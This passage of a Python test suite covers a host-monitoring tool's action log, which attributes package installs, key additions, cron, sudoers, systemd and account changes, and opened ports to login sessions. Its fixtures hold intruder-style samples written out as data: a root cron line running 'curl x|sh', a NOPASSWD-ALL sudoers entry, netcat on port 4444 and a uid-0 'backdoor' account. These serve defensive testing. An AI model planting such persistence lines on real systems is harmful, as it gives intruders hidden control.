        self.assertIsNone(a["object"]["sha256"])      # gone already: only what the kernel recorded
        self.assertNotIn("HiddenS3cr3t_x", json.dumps(a))

    def test_the_exec_rules_and_how_auditctl_lists_them(self):
        from arx.modules import sensors
        real = os.path.isdir
        with mock.patch("os.path.isdir", side_effect=lambda p: p in sensors.EXEC_DIRS or real(p)), \
                mock.patch("arx.modules.kcover.audit_rules", return_value=[]), \
                mock.patch("arx.modules.filewatch.sensitive_files", return_value=[]):
            rules = [r for r in sensors._wanted_rules() if r[-1] == sensors.EXEC_KEY]
        self.assertIn(["-a", "always,exit", "-F", "arch=b64", "-S", "execve", "-F", "dir=/tmp", "-F",
                       "auid!=4294967295", "-k", "arx_exec"], rules)
        listed = "-a always,exit -F arch=b64 -S execve -F dir=/tmp -F auid!=-1 -F key=arx_exec\n"
        pick = lambda d, sc="execve", arch="arch=b64": next(r for r in rules if f"dir={d}" in r and sc in r  # noqa
                                                            and arch in r)
        self.assertTrue(sensors._rule_present(pick("/tmp"), listed))
        self.assertFalse(sensors._rule_present(pick("/var/tmp"), listed))
        self.assertFalse(sensors._rule_present(pick("/tmp", arch="arch=b32"), listed))

    def test_from_audit_makes_the_actions(self):
        from arx.modules import sensors
        recs = [r for r in (sensors._user_record(x) for x in AUDIT_LINES) if r]
        st, out = {}, []
        with mock.patch.object(sensors, "poll_writers"), mock.patch.object(sensors, "take_action_records",
                                                                           return_value=recs):
            actionlog._from_audit(st, T0 + 10, out)
        whats = [a["what"] for a in out]
        self.assertEqual(whats, ["sudo", "su", "package_install"])
        self.assertEqual(out[0]["object"]["command"], "apt install htop")
        self.assertEqual(out[0]["who"]["user"] is not None or out[0]["who"]["loginuid"] == 1000, True)
        self.assertEqual(out[0]["certainty"], "strong")
        self.assertEqual(out[1]["object"]["account"], "root")
        self.assertEqual(out[2]["object"]["package"], "htop")
        self.assertEqual(out[2]["object"]["version"], "3.3.0-1.el9")
        self.assertIn("package_record", out[2]["why"])
        self.assertEqual(st["acct"][0]["acct"], "bob")
        self.assertEqual(len(st["sudo"]), 1)


# ── dpkg's log ───────────────────────────────────────────────────────────────
def dpkg_line(t, op, pkg, v1, v2):
    return time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(t)) + f" {op} {pkg} {v1} {v2}\n"


class FromDpkg(Isolated):
    def setUp(self):
        super().setUp()
        self.log = os.path.join(self.d, "dpkg.log")
        Path(self.log).write_text("")
        for p in (mock.patch.object(actionlog, "DPKG_LOG", self.log),
                  mock.patch.object(actionlog, "APT_HISTORY", os.path.join(self.d, "history.log"))):
            p.start()
            self.addCleanup(p.stop)
        self.st = {}
        actionlog._from_dpkg(self.st, T0, [])     # first time: where to start

    def feed(self, text, runs=()):
        with open(self.log, "a", encoding="utf-8", newline="\n") as f:
            f.write(text)
        out = []
        with mock.patch.object(sessexec, "runs", return_value=list(runs)):
            actionlog._from_dpkg(self.st, T0 + 60, out)
        return out

    def test_the_session_run_alive_then_is_strong(self):
        run = {"exe": "/usr/bin/dpkg", "t": T0 + 9.5, "exit": T0 + 12.2, "loginuid": 1000, "ses": 3, "pid": 9,
               "start": 1, "euid": 0, "pinned": True}
        out = self.feed(dpkg_line(T0 + 10, "install", "htop:arm64", "<none>", "3.3.0-1") +
                        dpkg_line(T0 + 11, "upgrade", "curl:arm64", "8.5.0-1", "8.6.0-1") +
                        dpkg_line(T0 + 12, "remove", "nano:arm64", "7.2-1", "<none>") +
                        "2026-12-20 10:00:00 status installed htop:arm64 3.3.0-1\n", runs=[run])
        self.assertEqual([a["what"] for a in out], ["package_install", "package_upgrade", "package_remove"])
        self.assertTrue(all(a["certainty"] == "strong" for a in out))
        self.assertEqual(out[0]["why"], ["kernel_session", "package_run"])
        self.assertEqual(out[0]["undo"], {"op": "remove", "package": "htop"})
        self.assertEqual(out[1]["object"]["before"], "8.5.0-1")
        self.assertEqual(out[1]["undo"], {"op": "install_version", "package": "curl", "version": "8.5.0-1"})
        self.assertEqual(out[2]["undo"]["version"], "7.2-1")

    def test_after_the_run_ended_it_is_not_that_session(self):
        run = {"exe": "/usr/bin/dpkg", "t": T0, "exit": T0 + 2, "loginuid": 1000, "ses": 3, "pinned": True}
        out = self.feed(dpkg_line(T0 + 40, "install", "x", "<none>", "1"), runs=[run])
        self.assertEqual(out[0]["certainty"], "weak")
        self.assertEqual(out[0]["why"], ["no_session"])

    def test_the_lock_record_then_a_sudo_command_then_apt_s_note(self):
        self.st["pkglock"] = [{"t": T0 + 5, "who": actionlog.who_service(0, exe="/usr/bin/dpkg"),
                               "why": ["kernel_service"]}]
        out = self.feed(dpkg_line(T0 + 10, "install", "a", "<none>", "1"))
        # the kernel says no login session ran it; on whose behalf, it does not say (systemd-run apt …)
        self.assertEqual((out[0]["certainty"], out[0]["who"].get("service")), ("weak", True))
        self.assertIn("no_login", out[0]["why"])
        self.st["pkglock"] = []
        self.st["sudo"] = [{"t": T0 + 100, "who": actionlog.who_session(1000, 3), "cmd": "apt-get install b"}]
        out = self.feed(dpkg_line(T0 + 130, "install", "b", "<none>", "1"))
        self.assertEqual((out[0]["certainty"], out[0]["why"]), ("weak", ["near_command"]))
        self.st["sudo"] = []
        self.st["apt_req"] = [{"t": T0 + 200, "t1": T0 + 210, "by": "carol", "pkgs": ["c"]}]
        out = self.feed(dpkg_line(T0 + 205, "install", "c", "<none>", "1"))
        self.assertEqual((out[0]["who"]["user"], out[0]["why"]), ("carol", ["requested_by"]))

    def test_versions_in_debian_order(self):
        self.assertEqual(actionlog._vercmp("1.2-1", "1.10-1"), -1)
        self.assertEqual(actionlog._vercmp("1:1.0", "2.0"), 1)
        self.assertEqual(actionlog._vercmp("1.0~rc1", "1.0"), -1)
        self.assertEqual(actionlog._vercmp("1.0-1", "1.0-1"), 0)
        out = self.feed(dpkg_line(T0 + 300, "upgrade", "d", "2.0-1", "1.9-1"))
        self.assertEqual(out[0]["what"], "package_downgrade")

    def test_a_rotated_log_is_read_to_its_end_first(self):
        with open(self.log, "a", encoding="utf-8", newline="\n") as f:
            f.write(dpkg_line(T0 + 1, "install", "old", "<none>", "1"))
        os.rename(self.log, self.log + ".1")
        Path(self.log).write_text(dpkg_line(T0 + 2, "install", "new", "<none>", "1"))
        out = self.feed("")
        self.assertEqual([a["object"]["package"] for a in out], ["old", "new"])


# ── the sensitive files ──────────────────────────────────────────────────────
def key_line(seed: bytes) -> tuple[str, str]:
    import base64
    blob = b"\x00\x00\x00\x0bssh-ed25519" + b"\x00\x00\x00\x20" + hashlib.sha256(seed).digest()
    fp = "SHA256:" + base64.b64encode(hashlib.sha256(blob).digest()).decode().rstrip("=")
    return f"ssh-ed25519 {base64.b64encode(blob).decode()} k", fp


class FromFiles(Isolated):
    def setUp(self):
        super().setUp()
        self.st = {"started": T0}
        self.contents = {}
        self.writers = {}
        for p in (mock.patch.object(actionlog, "_content", side_effect=lambda p: self.contents.get(p)),
                  mock.patch("arx.modules.sensors.writers_of", side_effect=lambda p, s=None: self.writers.get(p, [])),
                  mock.patch("arx.modules.sensors.authors_of", side_effect=lambda p, s=None: self.writers.get(p, [])),
                  mock.patch("os.lstat", side_effect=lambda p: os.stat_result((0o100600, 99, 7, 1, 0, 0, 1, 0,
                                                                                  T0, T0)))):
            p.start()
            self.addCleanup(p.stop)

    def state(self, path, group, data, **kw):
        self.contents[path] = data
        return {path: {"g": group, "sha": hashlib.sha256(data).hexdigest(), "mode": 0o600, "uid": 1000,
                       "gid": 1000, **kw}}

    def run_files(self, now_files, now=T0 + 30):
        out = []
        actionlog._from_files(self.st, now, out, now_files=now_files)
        return out

    def test_the_first_look_records_nothing_but_keeps_the_state(self):
        k1, _ = key_line(b"1")
        out = self.run_files(self.state("/home/a/.ssh/authorized_keys", "authorized_keys_users", k1.encode()))
        self.assertEqual(out, [])
        self.assertTrue(self.st["files_init"])
        self.assertIsNotNone(self.st["files"]["/home/a/.ssh/authorized_keys"]["blob"])

    def test_a_key_added_by_a_session_is_strong_and_names_the_key(self):
        k1, _ = key_line(b"1")
        k2, fp2 = key_line(b"2")
        p = "/home/a/.ssh/authorized_keys"
        self.run_files(self.state(p, "authorized_keys_users", k1.encode()))
        self.writers[p] = [{"at": T0 + 20, "auid": "1000", "ses": "3", "uid": "1000", "pid": "77", "exe": "/usr/bin/tee",
                            "ino": "99", "boot": actionlog.boot_id()}]
        out = self.run_files(self.state(p, "authorized_keys_users", (k1 + "\n" + k2).encode()))
        self.assertEqual([a["what"] for a in out], ["ssh_key_add"])
        a = out[0]
        self.assertEqual(a["object"]["fingerprint"], fp2)
        self.assertEqual((a["certainty"], a["why"]), ("strong", ["kernel_audit", "inode"]))
        self.assertEqual(a["who"]["loginuid"], 1000)
        self.assertEqual(a["undo"]["op"], "remove_key")
        self.assertEqual(actionlog.blob(a["undo"]["blob"]), (k1 + "\n" + k2).encode())

    def test_without_a_writer_record_it_is_the_owner_and_weak(self):
        p = "/etc/cron.d/backdoor"
        self.run_files({})
        out = self.run_files(self.state(p, "cron", b"* * * * * root curl x|sh\n", uid=0))
        self.assertEqual(out[0]["what"], "task_create")
        self.assertEqual((out[0]["certainty"], out[0]["why"]), ("weak", ["owner", "dates", "no_audit"]))
        self.assertEqual(out[0]["undo"]["op"], "quarantine")

    def test_a_sudo_command_naming_the_file_is_weak_but_names_the_session(self):
        p = "/etc/sudoers.d/90-x"
        self.run_files({})
        self.st["sudo"] = [{"t": T0 + 10, "who": actionlog.who_session(1000, 3), "cmd": f"tee {p}"}]
        out = self.run_files(self.state(p, "sudoers_d", b"x ALL=(ALL) NOPASSWD: ALL\n", uid=0))
        self.assertEqual(out[0]["what"], "sudo_change")
        self.assertEqual((out[0]["certainty"], out[0]["who"]["loginuid"]), ("weak", 1000))

    def test_systemd_enabling_for_a_session_is_the_session(self):
        unit = "/etc/systemd/system/web.service"
        link = "/etc/systemd/system/multi-user.target.wants/web.service"
        self.run_files(self.state(unit, "systemd", b"[Service]\nExecStart=/opt/web\n", uid=0))
        self.st["tools"] = [{"t": T0 + 20, "tool": "systemctl", "verb": "enable", "units": ["web"],
                             "who": actionlog.who_session(1000, 3), "sure": "strong", "why": ["kernel_session"],
                             "pid": 77, "start": 5, "euid": 0}]
        exits = mock.patch.object(sessexec, "exit_of", return_value=0)
        exits.start()
        self.addCleanup(exits.stop)
        self.writers[link] = [{"at": T0 + 21, "auid": "4294967295", "ses": "4294967295", "uid": "0", "pid": "1",
                               "exe": "/usr/lib/systemd/systemd", "boot": actionlog.boot_id()}]
        now = {**self.state(unit, "systemd", b"[Service]\nExecStart=/opt/web\n", uid=0),
               link: {"g": "systemd", "sha": None, "link": unit, "mode": 0o777, "uid": 0, "gid": 0}}
        out = self.run_files(now)
        self.assertEqual([a["what"] for a in out], ["service_enable"])
        self.assertEqual(out[0]["object"]["unit"], "web.service")
        self.assertEqual((out[0]["certainty"], out[0]["who"]["loginuid"]), ("strong", 1000))
        self.assertIn("names_object", out[0]["why"])
        self.assertEqual(out[0]["undo"], {"op": "disable", "unit": "web.service"})

    def test_what_systemd_writes_with_no_session_command_is_systemd(self):
        link = "/etc/systemd/system/timers.target.wants/x.timer"
        self.run_files({})
        self.writers[link] = [{"at": T0 + 21, "auid": "4294967295", "uid": "0", "pid": "1",
                               "exe": "/usr/lib/systemd/systemd"}]
        out = self.run_files({link: {"g": "systemd", "sha": None, "link": "/x", "mode": 0o777, "uid": 0, "gid": 0}})
        self.assertTrue(out[0]["who"]["service"])
        self.assertEqual((out[0]["certainty"], out[0]["why"]), ("weak", ["kernel_service", "no_login"]))

    def test_a_unit_created_changed_masked_and_removed(self):
        u = "/etc/systemd/system/m.service"
        self.run_files({})
        out = self.run_files(self.state(u, "systemd", b"[Service]\nExecStart=/tmp/m\n", uid=0))
        self.assertEqual((out[0]["what"], out[0]["undo"]["op"]), ("service_create", "disable_quarantine"))
        out = self.run_files(self.state(u, "systemd", b"[Service]\nExecStart=/tmp/n\n", uid=0))
        self.assertEqual(out[0]["what"], "service_change")
        self.assertEqual(out[0]["undo"]["op"], "restore")
        self.assertIsNotNone(actionlog.blob(out[0]["undo"]["blob"]))
        out = self.run_files({u: {"g": "systemd", "sha": None, "link": "/dev/null", "mode": 0o777, "uid": 0,
                                  "gid": 0}})
        self.assertEqual(out[0]["what"], "service_mask")
        out = self.run_files({})
        self.assertEqual(out[0]["what"], "service_remove")
        self.assertNotIn(u, self.st["files"])

    def test_a_unit_file_that_goes_is_not_the_last_systemctl_of_a_session(self):
        u = "/etc/systemd/system/web.service"
        self.run_files(self.state(u, "systemd", b"[Service]\nExecStart=/opt/web\n", uid=0))
        self.st["tools"] = [{"t": T0 + 40, "tool": "systemctl", "verb": "enable", "units": ["web"],
                             "who": actionlog.who_session(1000, 3), "sure": "strong", "why": ["kernel_session"]}]
        out = self.run_files({}, now=T0 + 60)
        self.assertEqual(out[0]["what"], "service_remove")
        self.assertNotEqual(out[0]["who"].get("loginuid"), 1000)
        self.assertEqual(out[0]["certainty"], "weak")

    def test_what_arx_itself_moves_away_is_arx(self):
        u = "/etc/systemd/system/evil.service"
        self.run_files(self.state(u, "systemd", b"[Service]\nExecStart=/tmp/m\n", uid=0))
        actionlog.note_arx(u, now=T0 + 25)
        self.addCleanup(actionlog._arx_did.clear)
        out = self.run_files({})
        self.assertEqual((out[0]["what"], out[0]["who"].get("arx"), out[0]["why"]),
                         ("service_remove", True, ["arx_itself"]))

    def test_quarantine_tells_the_log(self):
        from arx.modules.response import quarantine
        self.addCleanup(actionlog._arx_did.clear)
        with mock.patch.object(quarantine, "_open_evidence", return_value=None), \
                mock.patch("arx.modules.safepath.read_link", return_value=None):
            quarantine.quarantine_file("/etc/cron.d/evil")
        self.assertIn("/etc/cron.d/evil", actionlog._arx_did)

    def test_crontab_writing_for_its_session(self):
        p = "/var/spool/cron/crontabs/alice"
        self.run_files({})
        self.st["tools"] = [{"t": T0 + 20, "tool": "crontab", "user": "alice",
                             "who": actionlog.who_session(1000, 3), "sure": "strong", "why": ["kernel_session"]}]
        self.writers[p] = [{"at": T0 + 21, "auid": "4294967295", "uid": "0", "pid": "50", "exe": "/usr/bin/crontab"}]
        out = self.run_files(self.state(p, "cron", b"@reboot /home/alice/x\n"))
        self.assertEqual((out[0]["what"], out[0]["who"]["loginuid"]), ("task_create", 1000))
        self.assertIn("names_object", out[0]["why"])

    def test_an_unchanged_file_says_nothing(self):
        s = self.state("/etc/hosts", "hosts", b"127.0.0.1 localhost\n")
        self.run_files(s)
        self.assertEqual(self.run_files(s), [])

    def test_arx_s_own_files_as_arx_wrote_them_are_not_actions(self):
        p = "/etc/systemd/system/arx.service.d/10-arx.conf"
        self.run_files({})
        s = self.state(p, "systemd", b"[Service]\nRestart=always\n", uid=0)
        out = []
        actionlog._from_files(self.st, T0 + 30, out, now_files=s, own={p: s[p]["sha"]})
        self.assertEqual(out, [])
        s2 = self.state(p, "systemd", b"[Service]\nRestart=no\n", uid=0)
        actionlog._from_files(self.st, T0 + 60, out, now_files=s2, own={p: s[p]["sha"]})
        self.assertEqual([a["what"] for a in out], ["service_change"])    # changed by someone else: it is one

    def test_a_permission_change_is_a_write(self):
        s = self.state("/etc/profile", "shell_init", b"x\n", uid=0)
        self.run_files(s)
        s2 = {k: {**v, "mode": 0o666} for k, v in s.items()}
        out = self.run_files(s2)
        self.assertEqual(out[0]["what"], "file_write")


# ── accounts, groups and passwords ───────────────────────────────────────────
class FromAccounts(Isolated):
    def setUp(self):
        super().setUp()
        self.root = os.path.join(self.d, "root")
        os.makedirs(self.root + "/etc")
        self.write(["root:x:0:0:root:/root:/bin/bash"], ["root:x:0:", "docker:x:999:"], ["root:!:19000:0:99999:7:::"])
        self.st = {"started": T0}
        actionlog._from_accounts(self.st, T0, [], root=self.root)

    def write(self, passwd, group, shadow):
        for name, lines in (("passwd", passwd), ("group", group), ("shadow", shadow)):
            Path(f"{self.root}/etc/{name}").write_text("\n".join(lines) + "\n")
            os.utime(f"{self.root}/etc/{name}", ns=(time.time_ns(), time.time_ns()))

    def test_created_added_to_docker_and_password(self):
        time.sleep(0.01)
        self.write(["root:x:0:0:root:/root:/bin/bash", "bob:x:1001:1001::/home/bob:/bin/bash"],
                   ["root:x:0:", "docker:x:999:bob"], ["root:!:19000:0:99999:7:::", "bob:$6$x:19500:0:99999:7:::"])
        self.st["acct"] = [{"t": T0 + 5, "type": "ADD_USER", "acct": "bob", "who": actionlog.who_session(1000, 3),
                            "why": ["kernel_audit"]}]
        out = []
        actionlog._from_accounts(self.st, T0 + 30, out, root=self.root)
        self.assertEqual([a["what"] for a in out], ["account_create", "group_add"])
        self.assertEqual((out[0]["certainty"], out[0]["why"]), ("strong", ["kernel_audit", "names_object"]))
        self.assertEqual(out[0]["undo"], {"op": "lock_account", "account": "bob"})
        self.assertEqual(out[1]["object"], {"account": "bob", "group": "docker"})
        time.sleep(0.01)
        self.write(["root:x:0:0:root:/root:/bin/bash", "bob:x:1001:1001::/home/bob:/bin/sh"],
                   ["root:x:0:", "docker:x:999:"], ["root:!:19000:0:99999:7:::", "bob:!$6$x:19501:0:99999:7:::"])
        out = []
        actionlog._from_accounts(self.st, T0 + 60, out, root=self.root)
        self.assertEqual(sorted(a["what"] for a in out), ["account_change", "account_lock", "group_remove"])
        ch = next(a for a in out if a["what"] == "account_change")
        self.assertEqual(ch["object"]["fields"], ["shell"])
        self.assertNotIn("$6$", json.dumps(self.st) + json.dumps(out))   # the hash never leaves the reader

    def test_nothing_changed_reads_nothing(self):
        with mock.patch("arx.modules.users.read_passwd") as rp:
            actionlog._from_accounts(self.st, T0 + 1, [], root=self.root)
        rp.assert_not_called()


# ── ports and containers ─────────────────────────────────────────────────────
class PortsAndContainers(Isolated):
    def test_a_port_opened_by_a_session(self):
        from arx.modules import portwatch
        out = []
        with mock.patch.object(portwatch, "take_actions", return_value=[
                {"at": T0, "port": 4444, "proto": "tcp", "host": "0.0.0.0", "uid": 0, "pid": 9, "start": 1,
                 "exe": "/tmp/nc", "loginuid": 1000, "ses": 3, "pinned": True},
                {"at": T0, "port": 8080, "proto": "tcp", "uid": 33, "pid": 10, "exe": "/usr/sbin/nginx",
                 "loginuid": None, "ses": None, "pinned": True, "unit": "nginx.service"}]):
            actionlog._from_ports({}, T0, out)
        self.assertEqual((out[0]["who"]["loginuid"], out[0]["certainty"]), (1000, "strong"))
        self.assertEqual(out[0]["undo"]["op"], "stop_and_block")
        self.assertTrue(out[1]["who"]["service"])

    def test_portwatch_keeps_the_session_of_the_owner(self):
        from arx.modules import portwatch
        portwatch.take_actions()
        with mock.patch.object(sessexec, "identity", return_value={"loginuid": 1000, "ses": 3, "euid": 0,
                                                                   "start": 7, "pinned": True}):
            portwatch._note_action({"at": T0, "item": "tcp:4444", "host": "0.0.0.0", "port": 4444, "uid": 0,
                                    "pid": 9, "exe": "/tmp/nc", "cgroup": "/user.slice/user-1000.slice/session-3.scope"},
                                   "tcp")
        got = portwatch.take_actions()
        self.assertEqual((got[0]["loginuid"], got[0]["ses"], got[0]["proto"]), (1000, 3, "tcp"))
        self.assertEqual(portwatch.take_actions(), [])

    def test_a_new_script_in_a_web_root(self):
        from arx.modules import webroots
        root = os.path.join(self.d, "www")
        os.makedirs(root)
        webroots.take_new()                         # what other tests left
        webroots.scan([root], uids={33})            # the first look only seeds
        p = os.path.join(root, "x.php")
        Path(p).write_text("<?php echo 1;")
        os.utime(root, ns=(time.time_ns() + 10 ** 9, time.time_ns() + 10 ** 9))
        webroots.scan([root], uids={33})
        out = []
        actionlog._from_webroots({}, time.time(), out)
        self.assertEqual((out[0]["what"], out[0]["object"]["path"], out[0]["certainty"]), ("file_create", p, "weak"))
        self.assertEqual(out[0]["object"]["sha256_after"], hashlib.sha256(b"<?php echo 1;").hexdigest())
        self.assertEqual(webroots.take_new(), [])

    def test_a_new_container_after_a_docker_run_of_that_name(self):
        root = os.path.join(self.d, "r")
        cid = "a" * 64
        os.makedirs(root + actionlog.DOCKER_DIR)
        st = {}
        actionlog._from_containers(st, T0, [], root=root)
        os.makedirs(f"{root}{actionlog.DOCKER_DIR}/{cid}")
        os.utime(root + actionlog.DOCKER_DIR, ns=(time.time_ns() + 10 ** 9, time.time_ns() + 10 ** 9))
        st["tools"] = [{"t": time.time(), "tool": "ctr", "verb": "run", "name": "web",
                        "who": actionlog.who_session(1000, 3), "sure": "strong", "why": ["kernel_session"]}]
        out = []
        with mock.patch("arx.modules.containers._summary", return_value={"name": "/web", "image": "nginx"}):
            actionlog._from_containers(st, time.time(), out, root=root)
        self.assertEqual(out[0]["what"], "container_start")
        self.assertEqual((out[0]["certainty"], out[0]["object"]["container"]), ("strong", "web"))
        self.assertEqual(out[0]["undo"], {"op": "stop_container", "id": cid})


# ── the Arx account, repeats, the index and the collector ────────────────────
class Attribution(Isolated):
    def test_the_change_window_of_an_arx_account(self):
        st = {}
        acts = [self.act(t=T0 + 10), self.act(t=T0 + 100)]
        ws = [{"account": "mauricio", "loginuid": 1000, "ses": 3, "since": T0, "until": T0 + 60}]
        actionlog._windows(st, acts, T0 + 120, fetch=lambda: ws)
        self.assertEqual(acts[0]["who"]["arx_account"], "mauricio")
        self.assertIn("arx_window", acts[0]["why"])
        self.assertNotIn("arx_account", acts[1]["who"])
        other = [self.act(t=T0 + 10)]
        other[0]["who"]["ses"] = 4
        actionlog._windows(st, other, T0 + 120, fetch=lambda: [])
        self.assertNotIn("arx_account", other[0]["who"])     # same person, another session: not the window
        self.assertEqual(len(st["windows"]), 1)              # remembered after the gate forgot it

    def test_no_session_action_does_not_ask_the_gate(self):
        asked = []
        actionlog._windows({}, [self.act(user="bob")], T0, fetch=lambda: asked.append(1) or [])
        self.assertEqual(asked, [])

    def test_repeats_are_counted_and_written_once_when_the_window_ends(self):
        st = {}
        first = actionlog._coalesce(st, [self.act(t=T0)], T0)
        self.assertEqual(len(first), 1)
        self.assertEqual(actionlog._coalesce(st, [self.act(t=T0 + 5), self.act(t=T0 + 6)], T0 + 6), [])
        self.assertEqual(len(actionlog._coalesce(st, [self.act("package_install", package="x")], T0 + 7)), 1)
        later = actionlog._coalesce(st, [], T0 + actionlog.REPEAT_S + 1)
        self.assertEqual(later[0]["repeat"]["n"], 2)
        self.assertIn("2 vez", actionlog.describe(later[0]))

    def test_the_index(self):
        st = {}
        actionlog._index(st, [self.act(t=T0), self.act(user="bob", sure="weak"),
                              {**self.act(t=T0 + 1), "repeat": {"n": 3}}, {"kind": "actions_chain_start"}])
        self.assertEqual(st["index"]["alice"]["n"], 5)
        self.assertEqual((st["index"]["bob"]["n"], st["index"]["bob"]["weak"]), (1, 1))

    def test_collect_writes_what_the_sources_found(self):
        def src(st, now, out):
            out.append(self.act(t=now - 5))
        empty = lambda st, now, out: None  # noqa: E731
        with mock.patch.multiple(actionlog, _from_execs=src, _from_audit=empty, _from_dpkg=empty,
                                 _from_files=empty, _from_accounts=empty, _from_ports=empty,
                                 _from_containers=empty, _from_webroots=empty), \
                mock.patch.object(actionlog, "_gate_windows", return_value=[]):
            got = actionlog.collect({}, now=T0)
            self.assertEqual(got, [])
            self.assertEqual(len(actionlog.read("alice")), 1)
            self.assertEqual(actionlog.load_state()["index"]["alice"]["n"], 1)
            # a new chain is an incident (the witness knows where each chain starts)
            self.assertEqual([r["kind"] for r in self.recorded], ["actions_chain_start", "actions_anchor"])
            self.assertEqual(self.recorded[0]["sev"], "info")       # the first one: nothing was there before

    def test_a_source_that_fails_does_not_stop_the_others(self):
        def bad(st, now, out):
            raise OSError("boom")

        def src(st, now, out):
            out.append(self.act(t=now))
        empty = lambda st, now, out: None  # noqa: E731
        with mock.patch.multiple(actionlog, _from_execs=bad, _from_audit=src, _from_dpkg=empty, _from_files=empty,
                                 _from_accounts=empty, _from_ports=empty, _from_containers=empty,
                                 _from_webroots=empty), \
                mock.patch.object(actionlog, "_gate_windows", return_value=[]):
            actionlog.collect({}, now=T0)
        self.assertEqual(len(actionlog.read("alice")), 1)

    def test_a_quiet_sweep_writes_nothing(self):
        empty = lambda st, now, out: None  # noqa: E731
        with mock.patch.multiple(actionlog, _from_execs=empty, _from_audit=empty, _from_dpkg=empty,
                                 _from_files=empty, _from_accounts=empty, _from_ports=empty,
                                 _from_containers=empty, _from_webroots=empty):
            actionlog.collect({}, now=T0)
            sig = actionlog._file_sig(actionlog._state_path())
            with mock.patch.object(config, "write_json", wraps=config.write_json) as wj:
                actionlog.collect({}, now=T0 + 30)
            self.assertEqual([c for c in wj.call_args_list if str(c.args[0]).endswith(actionlog.STATE)], [])
            self.assertEqual(actionlog._file_sig(actionlog._state_path()), sig)

    def test_a_full_disk_keeps_what_was_collected_for_the_next_sweep(self):
        def src(st, now, out):
            out.append(self.act(t=now, command=f"c{now}"))
        empty = lambda st, now, out: None  # noqa: E731
        import errno
        with mock.patch.multiple(actionlog, _from_execs=src, _from_audit=empty, _from_dpkg=empty, _from_files=empty,
                                 _from_accounts=empty, _from_ports=empty, _from_containers=empty,
                                 _from_webroots=empty), \
                mock.patch.object(actionlog, "_gate_windows", return_value=[]):
            actionlog.collect({}, now=T0)
            with mock.patch.object(logchain, "_write_all", side_effect=OSError(errno.ENOSPC, "full")):
                actionlog.collect({}, now=T0 + 30)
            self.assertEqual(len(actionlog.load_state()["pending"]), 1)
            actionlog.collect({}, now=T0 + 60)
        self.assertEqual(len(actionlog.read("alice")), 3)
        self.assertNotIn("pending", actionlog.load_state())
        self.assertTrue(actionlog.verify()["ok"])

    def test_the_state_that_cannot_be_written_undoes_the_lines(self):
        actionlog.append([self.act()], now=T0)
        size = actionlog.live_path().stat().st_size
        real = config.write_json

        def fail(path, *a, **k):
            if str(path).endswith(actionlog.CHAIN):
                raise OSError(28, "full")
            return real(path, *a, **k)
        with mock.patch.object(config, "write_json", side_effect=fail):
            with self.assertRaises(OSError):
                actionlog.append([self.act()], now=T0 + 1)
        self.assertEqual(actionlog.live_path().stat().st_size, size)
        actionlog.append([self.act()], now=T0 + 2)
        self.assertEqual(actionlog.take_tamper(), [])

    def test_off_means_nothing(self):
        self.addCleanup(sessexec.ENABLED.__setitem__, 0, True)
        with mock.patch.object(actionlog, "_from_execs") as fe:
            self.assertEqual(actionlog.collect({"actions": {"enabled": False}}, now=T0), [])
        fe.assert_not_called()
        self.assertFalse(sessexec.ENABLED[0])
        with mock.patch("os.readlink") as rl:
            sessexec.note(3, 1, "user.slice/user-1000.slice/session-3.scope")
        rl.assert_not_called()

    def test_what_changes_the_system_is_never_rationed(self):
        """The review's PoC: 2000 program runs from /tmp and, among them, the useradd of the intruder."""
        def many(st, now, out):
            for i in range(2000):
                out.append(actionlog.action("exec_file", actionlog.who_session(1001, 9, euid=1001),
                                            {"path": f"/tmp/f/x{i}"}, now, "strong", ["kernel_session"], None,
                                            src="test", now=now))
            out.append(self.act("account_create", account="backdoor", uid=0, t=now))
            out.extend(self.act("package_install", package=f"p{i}", t=now) for i in range(30))
        empty = lambda st, now, out: None  # noqa: E731
        with mock.patch.multiple(actionlog, _from_execs=many, _from_audit=empty, _from_dpkg=empty,
                                 _from_files=empty, _from_accounts=empty, _from_ports=empty,
                                 _from_containers=empty, _from_webroots=empty), \
                mock.patch.object(actionlog, "_gate_windows", return_value=[]):
            actionlog.collect({}, now=T0)
        acts = [x for x in self.lines() if x.get("kind") == "action"]
        self.assertEqual(sum(1 for x in acts if x["what"] == "account_create"), 1)
        self.assertEqual(sum(1 for x in acts if x["what"] == "package_install"), 30)
        runs = [x for x in acts if x["what"] == "exec_file"]
        self.assertEqual(len(runs), actionlog.BURST_MAX)
        many_ = [x for x in acts if x["what"] == "many"]
        self.assertEqual([(m["object"]["n"], m["object"]["why"], m["object"]["folder"]) for m in many_],
                         [(2000 - actionlog.BURST_MAX, "burst", "/tmp/f")])
        self.assertEqual(many_[0]["who"]["user"], "bob")


# ── retention (decision 2) ───────────────────────────────────────────────────
class Retention(Isolated):
    def fill(self, days):
        for d in range(days):
            actionlog.append([self.act(t=T0 + d * DAY)], now=T0 + d * DAY)

    def test_the_reminder_every_8_days_from_the_first_day(self):
        sent = []
        actionlog.append([self.act(t=T0)], now=T0)
        for day in range(1, 25):
            actionlog.retention_tick({}, now=T0 + day * DAY, notify_send=sent.append)
        self.assertEqual(len(sent), 3)        # days 8, 16 and 24
        self.assertIn("90 días", sent[0])
        self.assertIn("arx users retention --days N", sent[0])
        self.assertEqual([r["kind"] for r in self.recorded if r["kind"] != "actions_chain_start"],
                         ["actions_retention"] * 3)

    def test_at_the_retention_it_asks_and_deletes_nothing_on_its_own(self):
        sent = []
        self.fill(3)
        actionlog.retention_tick({}, now=T0 + 88 * DAY, notify_send=sent.append)       # the regular reminder
        self.assertNotIn("arx users expired", sent[-1])
        before = {s["name"] for s in actionlog.load_chain()["segs"]}
        actionlog.retention_tick({}, now=T0 + 92.5 * DAY, notify_send=sent.append)     # 4.5 days later: at once
        self.assertEqual(len(sent), 2)
        self.assertIn("arx users expired", sent[-1])
        self.assertIn("correo", sent[-1])
        st = actionlog.load_chain()
        self.assertLessEqual(before, {s["name"] for s in st["segs"]})
        self.assertEqual(st.get("removed") or [], [])
        self.assertTrue(all((config.state_dir() / s["name"]).exists() for s in st["segs"]))
        self.assertEqual(self.recorded[-1]["kind"], "actions_expired")
        n = len(sent)
        actionlog.retention_tick({}, now=T0 + 93 * DAY, notify_send=sent.append)
        self.assertEqual(len(sent), n)        # not every sweep
        actionlog.retention_tick({}, now=T0 + 100.6 * DAY, notify_send=sent.append)
        self.assertEqual(len(sent), n + 1)    # again 8 days later

    def test_a_longer_retention_is_not_expired(self):
        self.fill(3)
        s = actionlog.status({"actions": {"retention_days": 120}}, now=T0 + 100 * DAY)
        self.assertEqual(s["expired"], [])
        s = actionlog.status({}, now=T0 + 100 * DAY)
